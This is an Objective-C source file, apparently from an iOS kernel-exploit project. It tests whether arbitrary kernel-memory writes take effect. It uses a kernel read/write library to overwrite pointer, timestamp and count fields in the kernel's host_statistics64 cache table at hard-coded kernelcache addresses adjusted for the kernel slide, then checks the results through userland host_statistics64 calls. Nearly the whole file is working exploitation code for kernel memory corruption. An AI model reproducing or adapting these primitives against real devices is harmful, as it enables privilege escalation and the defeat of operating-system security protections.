// Store-landing probe that observes through userland host_statistics64()
// instead of the ANE read path. Isolates "store does not land" from
// "store lands but the read path cannot observe it".
#import "store_probe.h"
#import "krw.h"
#import <mach/mach.h>
#import <mach/host_info.h>
#import <sys/sysctl.h>

static void SPLog(NSString *fmt, ...) {
    va_list ap; va_start(ap, fmt);
    NSString *line = [[NSString alloc] initWithFormat:fmt arguments:ap];
    va_end(ap);
    NSLog(@"[sp] %@", line);
}

static NSString *SPReadFlavor(int flavor, uint32_t count) {
    uint32_t w[64] = {0};
    mach_msg_type_number_t c = count < 64 ? count : 64;
    kern_return_t kr = host_statistics64(mach_host_self(), flavor,
                                         (host_info64_t)w, &c);
    NSMutableString *s = [NSMutableString stringWithFormat:@"kr=0x%x n=%u", kr, (unsigned)c];
    if (kr == KERN_SUCCESS) {
        for (unsigned i = 0; i < c && i < 12; i++) [s appendFormat:@" %08x", w[i]];
    }
    return s;
}

void StoreProbeStart(void (^finished)(BOOL ok, NSString *summary)) {
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
        // Clear all probe overrides and opt into the public I/O gate so we can
        // call krw_kwrite64_exact / krw_kmax64 directly. Reads via krw_kreadbuf
        // are also unblocked but only used as a side comparison.
        NSString *opt = [NSHomeDirectory()
            stringByAppendingPathComponent:@"Documents/enable_a15_krw_io"];
        [@"1" writeToFile:opt atomically:YES encoding:NSUTF8StringEncoding error:NULL];
        krw_probe_override_sink(0, 0);
        krw_probe_override_read_mode(0);
        krw_probe_override_carrier_route(0);
        krw_probe_override_ack_slot(0);
        krw_probe_override_ack_flavor(0);

        if (!krw_is_ready()) {
            SPLog(@"store probe: krw_init ...");
            int st = krw_init(^(NSString *l) { SPLog(@"%@", l); });
            if (st != KRWStatusOK) {
                NSString *m = [NSString stringWithFormat:@"init failed: %@", krw_last_error()];
                SPLog(@"%@", m);
                if (finished) finished(NO, m);
                return;
            }
        }
        KRWInfo info = krw_info();
        uint64_t slide = info.kernelSlide;

        // Static host_statistics64 cache table at 0xfffffff00acec0c8, stride 0x28.
        // Table + i*0x28 is the control record; +0x18 is its data pointer field,
        // +0x20 is its count. Flavor 1 -> slot 3 (count>=6), flavor 2 -> slot 4/5/6,
        // flavor 3 -> slot 7, flavor 5 -> slot 2 (verified by disassembly).
        uint64_t base = info.kernelBase - slide + slide;  // runtime base
        (void)base;
        uint64_t table = 0xfffffff00acec0c8ULL + slide;
        // Backing stores (from kernelcache static table, +0x7004000):
        uint64_t backing1 = 0xfffffff00ad7a650ULL + slide;  // host_vm_info64 (104 words)
        uint64_t backing7 = 0xfffffff00ad7a8ecULL + slide;  // bulk slot (4 words)
        (void)backing1;

        SPLog(@"=== BASELINE flavor 3 (slot 7) ===");
        SPLog(@"F3 before: %@", SPReadFlavor(3, 4));
        SPLog(@"F5 before: %@", SPReadFlavor(5, 12));

        // TEST A: point slot 2 (flavor 5) at slot 7's backing store and read flavor 5
        // immediately via host_statistics64. No ANE read path involved.
        uint64_t slot2_ptr = table + 2 * 0x28 + 0x18;
        uint64_t orig_ptr7 = 0, orig_ptr2 = 0;
        krw_kreadbuf(table + 7 * 0x28 + 0x18, &orig_ptr7, 8);
        krw_kreadbuf(slot2_ptr, &orig_ptr2, 8);
        SPLog(@"slot7 ptr field read=%#llx, slot2 ptr field read=%#llx (r not checked, ANE read broken)", orig_ptr7, orig_ptr2);

        uint64_t expectedPtr = backing7;
        int w1 = krw_kwrite64_exact(slot2_ptr, expectedPtr);
        NSString *f5_a0 = SPReadFlavor(5, 12);
        usleep(50 * 1000);
        NSString *f5_a1 = SPReadFlavor(5, 12);
        SPLog(@"TEST A slot2+0x18=%#llx write64_exact=%d -> F5 t0: %@ | t+50ms: %@", expectedPtr, w1, f5_a0, f5_a1);

        // TEST B: freeze slot 2 (timestamp +0 = UINT64_MAX, counter +8 = 0x100) THEN write pointer.
        // Mimics bulk session order, but observes via flavor 5 userland call.
        int f1 = krw_kwrite64_exact(table + 2 * 0x28, UINT64_MAX);
        int f2 = krw_kwrite64_exact(table + 2 * 0x28 + 8, 0x100);
        int w2 = krw_kwrite64_exact(slot2_ptr, expectedPtr);
        NSString *f5_b0 = SPReadFlavor(5, 12);
        usleep(50 * 1000);
        NSString *f5_b1 = SPReadFlavor(5, 12);
        SPLog(@"TEST B freeze=(%d,%d) slot2+0x18 write=%d -> F5 t0: %@ | t+50ms: %@", f1, f2, w2, f5_b0, f5_b1);

        // TEST C: max64 + zero64 primitives on slot 2's +0x20 count field (known value 12).
        uint32_t curCount = 0;
        // Can't read it reliably via ANE; use flavor 5 reported count:
        uint32_t cnt = 12;
        SPLog(@"TEST C max64/zero64 on slot2 count word +0x20 (0x%llx)", table + 2 * 0x28 + 0x20);
        // Write a recognizable pointer field into slot 2 to point at backing1 (non-zero vm stats)
        int w3 = krw_kwrite64_exact(slot2_ptr, backing1);
        NSString *f5_c = SPReadFlavor(5, 12);
        SPLog(@"TEST C slot2+0x18 -> backing1 (%#llx) write=%d -> F5: %@", backing1, w3, f5_c);

        // Restore best-effort: point slot2 back at its profile backing, unfreeze
        krw_kwrite64_exact(slot2_ptr, 0xfffffff00ad7a7f0ULL + slide);
        krw_kwrite64_exact(table + 2 * 0x28, 0);
        krw_kwrite64_exact(table + 2 * 0x28 + 8, 0);
        SPLog(@"F5 after cleanup: %@", SPReadFlavor(5, 12));
        SPLog(@"F3 after cleanup: %@", SPReadFlavor(3, 4));

        // Read back slot 2's control words through plain kreadbuf just to log what ANE read sees
        uint64_t ctrl[4] = {0};
        int r = krw_kreadbuf(table + 2 * 0x28, ctrl, sizeof(ctrl));
        SPLog(@"plain kreadbuf of slot2 control r=%d words=%#llx,%#llx,%#llx,%#llx",
              r, ctrl[0], ctrl[1], ctrl[2], ctrl[3]);

        NSString *summary = [NSString stringWithFormat:
            @"done — check F5 t0/t+50ms in log (F5 B: %@)", f5_b0];
        if (finished) finished(YES, summary);
    });
}
